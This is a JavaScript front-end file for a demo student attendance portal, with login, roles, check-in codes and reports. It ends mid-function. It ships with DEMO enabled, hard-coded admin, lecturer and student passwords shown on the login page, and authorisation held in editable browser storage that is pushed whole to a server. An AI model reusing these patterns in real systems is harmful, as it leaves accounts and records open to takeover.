"use strict";
/* =====================================================================
   SecureAttend portal – student attendance management (front-end demo)
   Roles: student · lecturer · admin.   Data lives in localStorage.
   Set DEMO=false for a real deployment (removes demo accounts/data and
   forces the first-run admin setup page). See the Deployment page.
   ===================================================================== */
const DEMO = true;
const MIN_RATE = 75;                       // attendance warning threshold (%)
const KEY = 'sa_db', SKEY = 'sa_s';
const ITER = 150000, IDLE = 15 * 60000;    // PBKDF2 iterations, idle timeout
const STATUSES = ['present', 'late', 'absent', 'excused'];
const DURATIONS = [5, 10, 15, 30];

/* ---------- helpers ---------- */
const enc = new TextEncoder();
const esc = s => String(s ?? '').replace(/[&<>"'`]/g, c => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;', '`': '&#96;' }[c]));
const b64 = a => btoa(String.fromCharCode(...new Uint8Array(a)));
const unb = s => Uint8Array.from(atob(s), c => c.charCodeAt(0));
const uid = () => b64(crypto.getRandomValues(new Uint8Array(9))).replace(/[+/=]/g, 'x');
const fmt = t => new Date(t).toLocaleString([], { dateStyle: 'medium', timeStyle: 'short' });
const fmtD = t => new Date(t).toLocaleDateString([], { day: 'numeric', month: 'short' });
const cap = s => s.charAt(0).toUpperCase() + s.slice(1);
const clock = sec => Math.floor(sec / 60) + ':' + String(sec % 60).padStart(2, '0');

/* ---------- storage (try/catch + in-memory fallback) ---------- */
let mem = null, smem = null;
const load = () => { try { const d = JSON.parse(localStorage.getItem(KEY)); if (d && d.v === 2) return d; } catch (e) { /* blocked or corrupt */ } return mem; };
const save = d => { mem = d; try { localStorage.setItem(KEY, JSON.stringify(d)); } catch (e) { /* keep in memory */ } if (remote) queuePush(); };
/* ---- optional server database (server.js + SQLite). Falls back to browser storage when no server is reachable. ---- */
let remote = false, dirty = false, pushing = false, ptimer = null;
function queuePush() { dirty = true; clearTimeout(ptimer); ptimer = setTimeout(push, 250); }
async function push() {
  if (pushing) { queuePush(); return; }
  pushing = true; dirty = false;
  try { await fetch('/api/db', { method: 'PUT', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify(mem) }); } catch (e) { /* retried on next change */ }
  pushing = false;
}
async function pull() {
  if (dirty || pushing) return false;
  try {
    const r = await fetch('/api/db', { cache: 'no-store' }); if (!r.ok) throw new Error('no server');
    const d = await r.json(); remote = true;
    if (d && d.v === 2 && d.users.length) { if (JSON.stringify(d) === JSON.stringify(mem)) return false; mem = d; try { localStorage.setItem(KEY, JSON.stringify(d)); } catch (e) { /* ignore */ } db = d; return true; }
    if (db.users.length) queuePush();   /* empty server database: seed it from what we have */
  } catch (e) { /* static hosting / file://: browser storage only */ }
  return false;
}
const sget = () => { try { return JSON.parse(sessionStorage.getItem(SKEY)) || smem; } catch (e) { return smem; } };
const sset = v => { smem = v; try { v ? sessionStorage.setItem(SKEY, JSON.stringify(v)) : sessionStorage.removeItem(SKEY); } catch (e) { /* ignore */ } };
let db = load() || { v: 2, users: [], courses: [], enrol: [], sessions: [], marks: [], excuses: [], log: [] };
/* tx: re-read the shared store, mutate, save (keeps two open tabs from overwriting each other). Never call audit() inside tx. */
const tx = fn => { db = load() || db; const r = fn(db); save(db); return r; };
const audit = (ev, who) => tx(d => { d.log.unshift({ t: Date.now(), ev, who: who || '-' }); d.log = d.log.slice(0, 200); });

/* ---------- security core ---------- */
async function hashPw(pw, saltB64) {
  const k = await crypto.subtle.importKey('raw', enc.encode(pw), 'PBKDF2', false, ['deriveBits']);
  return b64(await crypto.subtle.deriveBits({ name: 'PBKDF2', salt: unb(saltB64), iterations: ITER, hash: 'SHA-256' }, k, 256));
}
const newSalt = () => b64(crypto.getRandomValues(new Uint8Array(16)));
const safeEq = (a, b) => { if (typeof a !== 'string' || typeof b !== 'string' || a.length !== b.length) return false; let r = 0; for (let i = 0; i < a.length; i++) r |= a.charCodeAt(i) ^ b.charCodeAt(i); return r === 0; };
/* allow-list validators */
const vEmail = e => /^[^\s@<>]{1,64}@[^\s@<>]+\.[A-Za-z]{2,}$/.test(e) && e.length <= 120;
const vPw = p => p.length >= 8 && p.length <= 72 && /[a-z]/.test(p) && /[A-Z]/.test(p) && /\d/.test(p);
const vName = n => n.trim().length >= 2 && n.length <= 50 && !/[<>]/.test(n);
const vMatric = m => /^[A-Za-z0-9][A-Za-z0-9\/-]{3,19}$/.test(m);
const vCode = c => /^\d{6}$/.test(c);
const vCourseCode = c => /^[A-Z]{2,4} ?\d{3}$/.test(c);
const vTitle = t => t.length >= 3 && t.length <= 80 && !/[<>]/.test(t);
const vReason = r => r.length >= 10 && r.length <= 300 && !/[<>]/.test(r);
/* spreadsheet formula injection guard for CSV exports */
const csvCell = v => { let s = String(v ?? ''); if (/^[=+\-@\t\r]/.test(s)) s = "'" + s; return '"' + s.replace(/"/g, '""') + '"'; };
/* CSPRNG 6-digit code, rejection sampling to avoid modulo bias */
function genCode() { let v; do { v = crypto.getRandomValues(new Uint32Array(1))[0]; } while (v >= 4294000000); return String(v % 1000000).padStart(6, '0'); }
/* access control */
const ROLE_SETS = { auth: ['student', 'lecturer', 'admin'], student: ['student'], lecturer: ['lecturer'], staff: ['lecturer', 'admin'], admin: ['admin'] };
const canAccess = (role, need) => need === 'public' || (!!role && (ROLE_SETS[need] || []).includes(role));
const canManageCourse = (u, c) => !!u && !!c && (u.role === 'admin' || (u.role === 'lecturer' && c.lid === u.id));
const canSeeStudent = (u, sid) => !!u && (u.id === sid || u.role === 'admin');
const isLastAdmin = (d, id) => { const a = d.users.filter(x => x.role === 'admin' && x.active); return a.length === 1 && a[0].id === id; };
/* sign-ups can never choose their own role or status */
const buildUser = i => ({ id: uid(), name: String(i.name).trim(), email: String(i.email).trim().toLowerCase(), matric: String(i.matric || '').trim(), role: 'student', active: true, fails: 0, lock: 0, cfails: 0, clock: 0, created: Date.now() });
const sessOK = s => !!s && s.exp > Date.now();
const paramQuery = x => ({ sql: 'SELECT * FROM users WHERE email = ? AND active = 1', params: [x] });
const finished = s => !s.open || Date.now() > s.exp;
const codeValid = (s, code, now = Date.now()) => !!s && s.open === true && now <= s.exp && typeof s.code === 'string' && safeEq(s.code, code);
function rateOf(list) {
  const c = { present: 0, late: 0, absent: 0, excused: 0 };
  list.forEach(x => { if (Object.prototype.hasOwnProperty.call(c, x)) c[x]++; });
  const total = c.present + c.late + c.absent;
  return { ...c, total, rate: total ? Math.round((c.present + c.late) / total * 100) : null };
}

/* ---------- data helpers ---------- */
const uOf = (d, id) => d.users.find(x => x.id === id);
const cOf = (d, id) => d.courses.find(x => x.id === id);
const markOf = (d, sid, u) => d.marks.find(m => m.sid === sid && m.uid === u);
const statusOf = (d, s, u) => { const m = markOf(d, s.id, u); return m ? m.status : (finished(s) ? 'absent' : 'pending'); };
const sessOf = (d, cid) => d.sessions.filter(s => s.cid === cid).sort((a, b) => b.start - a.start);
const studentsOf = (d, cid) => d.enrol.filter(e => e.cid === cid).map(e => uOf(d, e.sid)).filter(Boolean).sort((a, b) => a.name.localeCompare(b.name));
const enrolledCourses = (d, u) => d.enrol.filter(e => e.sid === u).map(e => cOf(d, e.cid)).filter(Boolean);
const mineCourses = (d, u) => u.role === 'admin' ? d.courses : d.courses.filter(c => c.lid === u.id);
const courseStat = (d, u, cid) => rateOf(sessOf(d, cid).map(s => statusOf(d, s, u)));
const canViewStudent = (d, v, sid) => !!v && (v.role === 'admin' || v.id === sid || (v.role === 'lecturer' && d.enrol.some(e => e.sid === sid && (cOf(d, e.cid) || {}).lid === v.id)));
const studentsFor = (d, v) => { const ids = new Set(mineCourses(d, v).map(c => c.id)); return d.users.filter(x => x.role === 'student' && (v.role === 'admin' || d.enrol.some(e => e.sid === x.id && ids.has(e.cid)))).sort((a, b) => a.name.localeCompare(b.name)); };
const visCourses = (d, v, sid) => enrolledCourses(d, sid).filter(c => canManageCourse(v, c));
const overallFor = (d, v, sid) => { const l = []; visCourses(d, v, sid).forEach(c => sessOf(d, c.id).forEach(s => l.push(statusOf(d, s, sid)))); return rateOf(l); };
const openFor = (d, u) => d.sessions.filter(s => !finished(s) && d.enrol.some(e => e.sid === u && e.cid === s.cid) && !markOf(d, s.id, u));

/* ---------- session handling ---------- */
const flash = {};
function cur() {
  const s = sget();
  if (!sessOK(s)) { if (s) { sset(null); audit('Session expired', s.uid); flash.err = 'Your session expired. Please log in again.'; } return null; }
  const u = uOf(db, s.uid);
  if (!u || !u.active) { sset(null); return null; }
  s.exp = Date.now() + IDLE; sset(s); return u;
}
function actor() { db = load() || db; return cur(); }
const act = fn => function (e) { const w = actor(); if (!w) { render(); return; } return fn.call(this, e, w); };
const touch = () => { const s = sget(); if (sessOK(s)) { s.exp = Date.now() + IDLE; sset(s); } };
['click', 'keydown'].forEach(ev => addEventListener(ev, touch, { passive: true }));

/* ---------- seed ---------- */
async function seed() {
  db = load() || db;
  if (db.users.some(x => x.role === 'admin') || !DEMO) return;
  const mk = async (id, name, email, role, pw, extra) => { const salt = newSalt(); return Object.assign({ id, name, email, role, salt, hash: pw ? await hashPw(pw, salt) : '!', fails: 0, lock: 0, cfails: 0, clock: 0, active: true, created: Date.now() }, extra || {}); };
  const users = [
    await mk('adm1', 'System Admin', 'admin@ncc.edu', 'admin', 'Admin#2026'),
    await mk('lec1', 'Dr. Ngozi Adeyemi', 'lecturer@ncc.edu', 'lecturer', 'Lecturer#2026'),
    await mk('stu1', 'Demo Student', 'student@ncc.edu', 'student', 'Student#2026', { matric: 'NCC/CSC/000' })
  ];
  /* sample classmates cannot log in (no usable password hash) – they only fill the roster */
  for (const [id, name, m] of [['stu2', 'Ada Okafor', '001'], ['stu3', 'Tunde Bello', '002'], ['stu4', 'Chidi Eze', '003'], ['stu5', 'Zainab Musa', '004']])
    users.push(await mk(id, name, id + '@example.edu', 'student', null, { matric: 'NCC/CSC/' + m }));
  const DAY = 864e5, now = Date.now();
  const courses = [{ id: 'c1', code: 'CSC 401', title: 'Net Centric Computing', lid: 'lec1', created: now }, { id: 'c2', code: 'CSC 405', title: 'Software Engineering', lid: 'lec1', created: now }];
  const enrol = [];
  ['stu1', 'stu2', 'stu3', 'stu4', 'stu5'].forEach(s => enrol.push({ cid: 'c1', sid: s }));
  ['stu1', 'stu2', 'stu3'].forEach(s => enrol.push({ cid: 'c2', sid: s }));
  const pat = {
    c1: { days: [21, 14, 7, 1], stu1: ['present', 'present', 'late', 'absent'], stu2: ['present', 'present', 'present', 'present'], stu3: ['present', 'absent', 'present', 'present'], stu4: ['absent', 'absent', 'late', 'present'], stu5: ['present', 'present', 'excused', 'present'] },
    c2: { days: [18, 11, 4], stu1: ['present', 'absent', 'absent'], stu2: ['present', 'present', 'late'], stu3: ['present', 'present', 'present'] }
  };
  const sessions = [], marks = [];
  Object.entries(pat).forEach(([cid, p]) => p.days.forEach((dd, i) => {
    const id = 's_' + cid + i, start = now - dd * DAY;
    sessions.push({ id, cid, title: 'Lecture ' + (i + 1), start, exp: start + 10 * 60000, open: false, code: null });
    Object.keys(p).filter(k => k !== 'days').forEach(sid => marks.push({ sid: id, uid: sid, status: p[sid][i], t: start + 120000, by: 'self' }));
  }));
  tx(d => { Object.assign(d, { users, courses, enrol, sessions, marks, excuses: [], log: [{ t: now, ev: 'Demo data created', who: 'system' }] }); });
}

/* ---------- routing ---------- */
const NEED = { login: 'public', register: 'public', setup: 'public', security: 'public', project: 'public', testing: 'public', deploy: 'public', review: 'public',
  dashboard: 'auth', profile: 'auth', courses: 'auth', checkin: 'student', attendance: 'student', session: 'staff', report: 'staff', excuses: 'staff', students: 'staff', student: 'staff', users: 'admin', audit: 'admin' };
const route = () => { const [p, q] = location.hash.replace(/^#\/?/, '').split('?'); return { p: p || '', q: new URLSearchParams(q || '') }; };
const go = h => { if (location.hash === h) render(); else location.hash = h; };
let tick = null; const clearTick = () => { if (tick) { clearInterval(tick); tick = null; } };

function navHtml(u, p) {
  const L = [];
  if (u) {
    L.push(['dashboard', 'Dashboard']);
    if (u.role === 'student') L.push(['checkin', 'Check in'], ['attendance', 'My attendance']);
    L.push(['courses', 'Courses']);
    if (u.role !== 'student') L.push(['students', 'Students'], ['report', 'Reports'], ['excuses', 'Excuses']);
    if (u.role === 'admin') L.push(['users', 'Users'], ['audit', 'Audit log']);
    L.push(['profile', 'Profile']);
  }
  L.push(['security', 'Security'], ['project', 'Project docs']);
  L.push(...(u ? [['logout', 'Logout']] : [['login', 'Login'], ['register', 'Register']]));
  return '<a href="index.html">' + ic('left') + ' Public site</a>' + L.map(([k, t]) => `<a href="#/${k}"${k === p ? ' class="on" aria-current="page"' : ''}>${t}</a>`).join('');
}

async function render(keep) {
  clearTick();
  const app = $('#app'); app.onclick = app.onchange = null; app.onsubmit = e => e.preventDefault();
  db = load() || db;
  let { p, q } = route();
  if (!db.users.some(x => x.role === 'admin') && p !== 'setup') { go('#/setup'); return; }
  if (p === 'logout') { const u = cur(); if (u) audit('Logout', u.email); sset(null); flash.ok = 'You have been logged out.'; go('#/login'); return; }
  const u = cur();
  if (!p || !(p in NEED)) p = u ? 'dashboard' : 'login';
  if (!canAccess(u && u.role, NEED[p])) {
    if (!u) { flash.err = flash.err || 'Please log in to continue.'; go('#/login'); }
    else { audit('Access denied: ' + p, u.email); flash.err = 'Access denied: your role cannot open that page.'; go('#/dashboard'); }
    return;
  }
  if (u && (p === 'login' || p === 'register' || p === 'setup')) { go('#/dashboard'); return; }
  $('#nav').innerHTML = navHtml(u, p); $('#nav').classList.remove('open');
  const f = (flash.err ? `<div class="msg err" role="alert">${esc(flash.err)}</div>` : '') + (flash.ok ? `<div class="msg good" role="status">${esc(flash.ok)}</div>` : '');
  flash.err = flash.ok = '';
  try {
    app.innerHTML = f + await PAGES[p](u, q);
    if (BIND[p]) BIND[p](u, q);
    bindFilter(); bindShow();
  } catch (e) {
    console.error(e);
    app.innerHTML = '<div class="msg err" role="alert">Something went wrong. Please try again.</div>'; /* generic message: no stack traces to users */
  }
  if (!keep) { window.scrollTo(0, 0); app.focus({ preventScroll: true }); }
}

const field = (id, lbl, type = 'text', extra = '') => `<label for="${id}">${lbl}</label><input id="${id}" type="${type}" ${extra}>`;
const note = id => `<div id="${id}" aria-live="polite"></div>`;
const show = (id, t, ok) => { $('#' + id).innerHTML = `<div class="msg ${ok ? 'good' : 'err'}" role="${ok ? 'status' : 'alert'}">${esc(t)}</div>`; };
const badge = s => `<span class="badge st-${esc(s)}">${esc(cap(s))}</span>`;
const prog = r => r == null ? '<span class="mut">No sessions yet</span>' : `<progress max="100" value="${r}" class="${r < MIN_RATE ? 'low' : ''}" aria-label="Attendance ${r} percent"></progress>`;
const pct = r => r == null ? '–' : r + '%';
/* search / filter: rows carry data-s (searchable text) and data-<key> values; selects with data-f="<key>" filter on them */
const ds = (...a) => esc(a.join(' ').toLowerCase());
const matches = (text, q, checks) => text.includes(q.trim().toLowerCase()) && checks.every(([v, x]) => !v || v.toLowerCase() === x);
const fbar = (sel = []) => `<div class="toolbar"><div class="grow"><label for="q">Search</label><input id="q" type="search" maxlength="60" placeholder="Type to filter…"></div>${sel.map(([k, l, o]) => `<div><label for="f_${k}">${l}</label><select id="f_${k}" data-f="${k}"><option value="">All</option>${o.map(x => `<option>${esc(x)}</option>`).join('')}</select></div>`).join('')}<span id="fc" class="mut" aria-live="polite"></span></div>`;
function bindFilter() {
  const q = $('#q'); if (!q) return;
  const sels = [...document.querySelectorAll('select[data-f]')];
  const run = () => { let n = 0; document.querySelectorAll('tr[data-s]').forEach(r => { const ok = matches(r.dataset.s, q.value, sels.map(s => [s.value, r.dataset[s.dataset.f]])); r.hidden = !ok; if (ok) n++; }); $('#fc').textContent = n + ' shown'; };
  q.oninput = run; sels.forEach(s => { s.onchange = run; });
}
function bindShow() { const sp = $('#sp'); if (sp) sp.onchange = () => document.querySelectorAll('#p,#p2').forEach(i => { i.type = sp.checked ? 'text' : 'password'; }); }
const deny = msg => `<div class="msg err" role="alert">${esc(msg)}</div><a class="btn" href="#/dashboard">Back to dashboard</a>`;
function download(name, rows) {
  const body = rows.map(r => r.map(csvCell).join(',')).join('\r\n');
  const a = document.createElement('a'), url = URL.createObjectURL(new Blob(['﻿' + body], { type: 'text/csv' }));
  a.href = url; a.download = name.replace(/[^A-Za-z0-9_-]/g, '_') + '.csv'; document.body.appendChild(a); a.click(); a.remove();
  setTimeout(() => URL.revokeObjectURL(url), 1000);
}
const demoCard = () => DEMO ? `<div class="card narrow"><b>Demo accounts</b> <span class="mut">(demo build only: remove before going live)</span><div class="scroll"><table><tbody>
<tr><td>Student</td><td><code>student@ncc.edu</code></td><td><code>Student#2026</code></td></tr>
<tr><td>Lecturer</td><td><code>lecturer@ncc.edu</code></td><td><code>Lecturer#2026</code></td></tr>
<tr><td>Admin</td><td><code>admin@ncc.edu</code></td><td><code>Admin#2026</code></td></tr></tbody></table></div></div>` : '';

/* ---------- pages ---------- */
const PAGES = {
  login: async () => `<h1>Log in</h1><form id="f" class="card narrow" novalidate>${field('e', 'Email', 'email', 'autocomplete="username" maxlength="120" required')}${field('p', 'Password', 'password', 'autocomplete="current-password" maxlength="72" required')}<label class="chk"><input id="sp" type="checkbox"> <span>Show password</span></label><p class="mut">Forgot your password? Ask your administrator to reset it.</p>${note('m')}<button type="submit">Log in</button> <a href="#/register" class="mut">Create a student account</a></form>${demoCard()}`,

  register: async () => `<h1>Create a student account</h1><form id="f" class="card narrow" novalidate>${field('n', 'Full name', 'text', 'autocomplete="name" maxlength="50" required')}${field('m', 'Student ID', 'text', 'maxlength="20" placeholder="e.g. NCC/CSC/123" required')}${field('e', 'Email', 'email', 'autocomplete="email" maxlength="120" required')}${field('p', 'Password', 'password', 'autocomplete="new-password" maxlength="72" required')}<p class="mut">At least 8 characters with upper case, lower case and a number.</p>${field('p2', 'Confirm password', 'password', 'autocomplete="new-password" maxlength="72" required')}<label class="chk"><input id="sp" type="checkbox"> <span>Show passwords</span></label><label class="chk"><input id="ok" type="checkbox"> <span>I have read the <a href="privacy.html">privacy notice</a>.</span></label>${note('msg')}<button type="submit">Create account</button><p class="mut">Lecturer and admin accounts are created by an administrator. Already registered? <a href="#/login">Log in</a></p></form>`,

  setup: async () => `<h1>First-run setup</h1><form id="f" class="card narrow" novalidate><p class="mut">No administrator exists yet. Create the first one. This page closes permanently once an admin exists.</p>${field('n', 'Full name', 'text', 'maxlength="50" required')}${field('e', 'Email', 'email', 'maxlength="120" required')}${field('p', 'Password', 'password', 'autocomplete="new-password" maxlength="72" required')}${note('m')}<button type="submit">Create administrator</button></form>`,

  dashboard: async u => {
    if (u.role === 'student') {
      const cs = enrolledCourses(db, u.id), all = [];
      const rows = cs.map(c => { const st = courseStat(db, u.id, c.id); sessOf(db, c.id).forEach(s => all.push(statusOf(db, s, u.id)));
        return `<tr><td><b>${esc(c.code)}</b><br><span class="mut">${esc(c.title)}</span></td><td>${st.present + st.late} / ${st.total}</td><td>${st.excused}</td><td class="w">${prog(st.rate)}<span class="mut">${pct(st.rate)}</span></td></tr>`; }).join('');
      const ov = rateOf(all), open = openFor(db, u.id);
      const risk = cs.filter(c => { const r = courseStat(db, u.id, c.id).rate; return r != null && r < MIN_RATE; });
      return `<h1>Welcome, ${esc(u.name)}</h1>
${open.length ? `<div class="msg good" role="status"><b>${open.length} class${open.length > 1 ? 'es are' : ' is'} open for check-in.</b> <a href="#/checkin">Check in now →</a></div>` : ''}
${risk.length ? `<div class="msg warn" role="alert"><b>Attendance warning:</b> you are below ${MIN_RATE}% in ${risk.map(c => esc(c.code)).join(', ')}. <a href="#/attendance">Review your attendance</a> or request excuses for missed classes.</div>` : ''}
<div class="grid"><div class="card"><div class="stat">${pct(ov.rate)}</div>Overall attendance</div><div class="card"><div class="stat">${cs.length}</div>Courses enrolled</div><div class="card"><div class="stat">${ov.absent}</div>Classes missed</div></div>
<h2>My courses</h2><div class="card scroll"><table><thead><tr><th>Course</th><th>Attended</th><th>Excused</th><th>Rate</th></tr></thead><tbody>${rows || '<tr><td colspan="4" class="mut">You are not enrolled in any course yet. <a href="#/courses">Browse courses</a>.</td></tr>'}</tbody></table></div>`;
    }
    if (u.role === 'lecturer') {
      const cs = mineCourses(db, u), ids = new Set(cs.map(c => c.id));
      const open = db.sessions.filter(s => ids.has(s.cid) && !finished(s));
      const pend = db.excuses.filter(x => x.status === 'pending' && ids.has((db.sessions.find(s => s.id === x.sid) || {}).cid)).length;
      return `<h1>Welcome, ${esc(u.name)}</h1><div class="grid"><div class="card"><div class="stat">${cs.length}</div>Courses you teach</div><div class="card"><div class="stat">${open.length}</div>Open sessions</div><div class="card"><div class="stat">${pend}</div>Excuses to review</div></div>
<h2>Open sessions</h2><div class="card">${open.map(s => `<p><b>${esc((cOf(db, s.cid) || {}).code)}</b> · ${esc(s.title)} <a class="btn sm" href="#/session?id=${esc(s.id)}">Open roster</a></p>`).join('') || '<p class="mut">No class is open right now. Start one from <a href="#/courses">Courses</a>.</p>'}</div>
${(() => { const r = studentsFor(db, u).map(x => ({ x, o: overallFor(db, u, x.id) })).filter(v => v.o.rate != null && v.o.rate < MIN_RATE); return `<h2>Students at risk</h2><div class="card">${r.slice(0, 8).map(v => `<p><a href="#/student?id=${esc(v.x.id)}">${esc(v.x.name)}</a> <span class="mut">${esc(v.x.matric || '')}</span> <span class="badge st-absent">${v.o.rate}%</span></p>`).join('') || `<p class="mut">No student is below ${MIN_RATE}%.</p>`}<a href="#/students">All students</a></div>`; })()}
${pend ? '<div class="msg warn"><a href="#/excuses">Review pending excuse requests</a></div>' : ''}`;
    }
    const st = [['users', db.users.length, 'Users'], ['c', db.courses.length, 'Courses'], ['s', db.sessions.length, 'Class sessions'], ['m', db.marks.length, 'Attendance records']];
    return `<h1>Admin dashboard</h1><div class="grid">${st.map(x => `<div class="card"><div class="stat">${x[1]}</div>${x[2]}</div>`).join('')}</div>
<h2>Recent security events</h2><div class="card scroll"><table><thead><tr><th>Time</th><th>Event</th><th>User</th></tr></thead><tbody>${db.log.slice(0, 6).map(l => `<tr><td>${esc(fmt(l.t))}</td><td>${esc(l.ev)}</td><td>${esc(l.who)}</td></tr>`).join('')}</tbody></table><p><a href="#/audit">Full audit log →</a></p></div>`;
  },

  profile: async u => `<h1>My profile</h1><div class="two"><form id="fn" class="card" novalidate><h3>Details</h3><p>Email: <b>${esc(u.email)}</b><br>${u.matric ? 'Student ID: <b>' + esc(u.matric) + '</b><br>' : ''}Role: <span class="pill">${esc(u.role)}</span><br>Joined: ${esc(new Date(u.created).toLocaleDateString())}</p>${field('n', 'Display name', 'text', `value="${esc(u.name)}" maxlength="50"`)}${note('m1')}<button type="submit">Save name</button></form>
<form id="fp" class="card" novalidate><h3>Change password</h3>${field('cp', 'Current password', 'password', 'autocomplete="current-password" maxlength="72"')}${field('np', 'New password', 'password', 'autocomplete="new-password" maxlength="72"')}${note('m2')}<button type="submit">Update password</button></form></div>`,

  courses: async u => {
    if (u.role === 'student') {
      const mine = new Set(enrolledCourses(db, u.id).map(c => c.id));
      return `<h1>Courses</h1>${fbar([['st', 'Show', ['Enrolled', 'Not enrolled']]])}<div class="card scroll"><table><thead><tr><th>Code</th><th>Title</th><th>Lecturer</th><th></th></tr></thead><tbody>${db.courses.map(c => `<tr data-s="${ds(c.code, c.title, (uOf(db, c.lid) || {}).name)}" data-st="${mine.has(c.id) ? 'enrolled' : 'not enrolled'}"><td><b>${esc(c.code)}</b></td><td>${esc(c.title)}</td><td>${esc((uOf(db, c.lid) || {}).name || 'Unassigned')}</td><td>${mine.has(c.id) ? `<button class="sm sec" data-un="${esc(c.id)}">Leave</button>` : `<button class="sm" data-en="${esc(c.id)}">Enrol</button>`}</td></tr>`).join('') || '<tr><td colspan="4" class="mut">No courses have been created yet.</td></tr>'}</tbody></table></div>`;
    }
    if (u.role === 'lecturer') {
      const cs = mineCourses(db, u);
      return `<h1>My courses</h1>${note('m')}${cs.map(c => `<div class="card"><h3>${esc(c.code)} · ${esc(c.title)}</h3><p class="mut">${studentsOf(db, c.id).length} enrolled students · <a href="#/report?cid=${esc(c.id)}">Attendance report</a></p>
<form data-ns="${esc(c.id)}" novalidate><div class="row">${field('t' + c.id, 'New class session title', 'text', 'maxlength="80" placeholder="e.g. Lecture 5: Web security" required')}<div><label for="d${esc(c.id)}">Code valid for</label><select id="d${esc(c.id)}">${DURATIONS.map(x => `<option value="${x}"${x === 10 ? ' selected' : ''}>${x} minutes</option>`).join('')}</select></div><button type="submit">Open session</button></div></form>
<h4>Recent sessions</h4>${sessOf(db, c.id).slice(0, 5).map(s => `<p>${esc(fmt(s.start))} · ${esc(s.title)} ${finished(s) ? '<span class="badge st-pending">Closed</span>' : '<span class="badge st-present">Open</span>'} <a class="btn sm ghost" href="#/session?id=${esc(s.id)}">Roster</a></p>`).join('') || '<p class="mut">No sessions yet.</p>'}</div>`).join('') || '<div class="card">An administrator has not assigned any course to you yet.</div>'}`;
    }
    const lects = db.users.filter(x => x.role === 'lecturer' && x.active);
    return `<h1>Courses</h1><form id="nc" class="card" novalidate><h3>Create a course</h3><div class="row">${field('cc', 'Course code', 'text', 'maxlength="8" placeholder="CSC 401" required')}${field('ct', 'Title', 'text', 'maxlength="80" required')}<div><label for="cl">Lecturer</label><select id="cl"><option value="">Unassigned</option>${lects.map(l => `<option value="${esc(l.id)}">${esc(l.name)}</option>`).join('')}</select></div><button type="submit">Create</button></div>${note('m')}</form>
${fbar()}<div class="card scroll"><table><thead><tr><th>Code</th><th>Title</th><th>Lecturer</th><th>Students</th><th>Sessions</th><th></th></tr></thead><tbody>${db.courses.map(c => `<tr data-s="${ds(c.code, c.title)}"><td><b>${esc(c.code)}</b></td><td>${esc(c.title)}</td><td><select data-lc="${esc(c.id)}" aria-label="Lecturer for ${esc(c.code)}"><option value="">Unassigned</option>${lects.map(l => `<option value="${esc(l.id)}"${l.id === c.lid ? ' selected' : ''}>${esc(l.name)}</option>`).join('')}</select></td><td>${studentsOf(db, c.id).length}</td><td>${sessOf(db, c.id).length}</td><td><a class="btn sm ghost" href="#/report?cid=${esc(c.id)}">Report</a> <button class="sm sec" data-dc="${esc(c.id)}">Delete</button></td></tr>`).join('') || '<tr><td colspan="6" class="mut">No courses yet.</td></tr>'}</tbody></table></div>`;
  },

  checkin: async u => {
    const open = openFor(db, u.id);
    return `<h1>Check in</h1><form id="f" class="card narrow" novalidate><p>Enter the 6-digit code shown by your lecturer.</p><label for="c">Attendance code</label><input id="c" class="codein" inputmode="numeric" autocomplete="one-time-code" maxlength="6" pattern="[0-9]{6}" placeholder="••••••" required>${note('m')}<button type="submit">Mark me present</button></form>
<h2>Classes open for you</h2><div class="card">${open.map(s => `<p><b>${esc((cOf(db, s.cid) || {}).code)}</b> · ${esc(s.title)} <span class="mut">· closes ${esc(fmt(s.exp))}</span></p>`).join('') || '<p class="mut">No class is open for check-in right now.</p>'}</div>`;
  },

  attendance: async (u, q) => {
    const cs = enrolledCourses(db, u.id);
    const rows = [];
    cs.forEach(c => sessOf(db, c.id).forEach(s => rows.push({ c, s, st: statusOf(db, s, u.id), ex: db.excuses.filter(x => x.sid === s.id && x.uid === u.id).pop() })));
    rows.sort((a, b) => b.s.start - a.s.start);
    const cards = cs.map(c => { const st = courseStat(db, u.id, c.id); return `<div class="card"><b>${esc(c.code)}</b> <span class="mut">${esc(c.title)}</span>${prog(st.rate)}<div class="stat">${pct(st.rate)}</div><span class="mut">${st.present} present · ${st.late} late · ${st.absent} absent · ${st.excused} excused</span>${st.rate != null && st.rate < MIN_RATE ? '<div class="msg warn">Below the ' + MIN_RATE + '% requirement.</div>' : ''}</div>`; }).join('');
    let form = '';
    const exId = q.get('ex');
    if (exId) {
      const r = rows.find(x => x.s.id === exId);
      form = r && finished(r.s) && r.st === 'absent' && !(r.ex && r.ex.status !== 'rejected')
        ? `<form id="fx" class="card" novalidate data-sid="${esc(r.s.id)}"><h3>Excuse request: ${esc(r.c.code)} · ${esc(r.s.title)} (${esc(fmtD(r.s.start))})</h3><label for="rs">Reason (10–300 characters)</label><textarea id="rs" rows="3" maxlength="300"></textarea>${note('m')}<button type="submit">Submit request</button> <a class="btn ghost" href="#/attendance">Cancel</a></form>`
        : '<div class="msg err" role="alert">That session cannot be excused.</div>';
    }
    return `<h1>My attendance</h1>${form}<div class="grid">${cards || '<div class="card">You are not enrolled in any course. <a href="#/courses">Browse courses</a></div>'}</div>
<h2>History</h2>${fbar([['course', 'Course', cs.map(c => c.code)], ['status', 'Status', ['Present', 'Late', 'Absent', 'Excused', 'Pending']]])}<div class="card scroll"><table><thead><tr><th>Date</th><th>Course</th><th>Session</th><th>Status</th><th>Excuse</th></tr></thead><tbody>${rows.map(({ c, s, st, ex }) => `<tr data-s="${ds(c.code, c.title, s.title, st)}" data-course="${esc(c.code.toLowerCase())}" data-status="${esc(st)}"><td>${esc(fmt(s.start))}</td><td>${esc(c.code)}</td><td>${esc(s.title)}</td><td>${badge(st)}</td><td>${ex ? badge(ex.status) : (st === 'absent' && finished(s) ? `<a class="btn sm ghost" href="#/attendance?ex=${esc(s.id)}">Request excuse</a>` : '–')}</td></tr>`).join('') || '<tr><td colspan="5" class="mut">No sessions yet.</td></tr>'}</tbody></table></div>`;
  },

  session: async (u, q) => {
    const s = db.sessions.find(x => x.id === q.get('id')), c = s && cOf(db, s.cid);
    if (!s || !c || !canManageCourse(u, c)) { if (s) audit('Blocked session access', u.email); return deny('Session not found.'); }
    const live = !finished(s), roster = studentsOf(db, c.id);
    const cnt = { present: 0, late: 0, absent: 0, excused: 0, pending: 0 };
    roster.forEach(st => { cnt[statusOf(db, s, st.id)]++; });
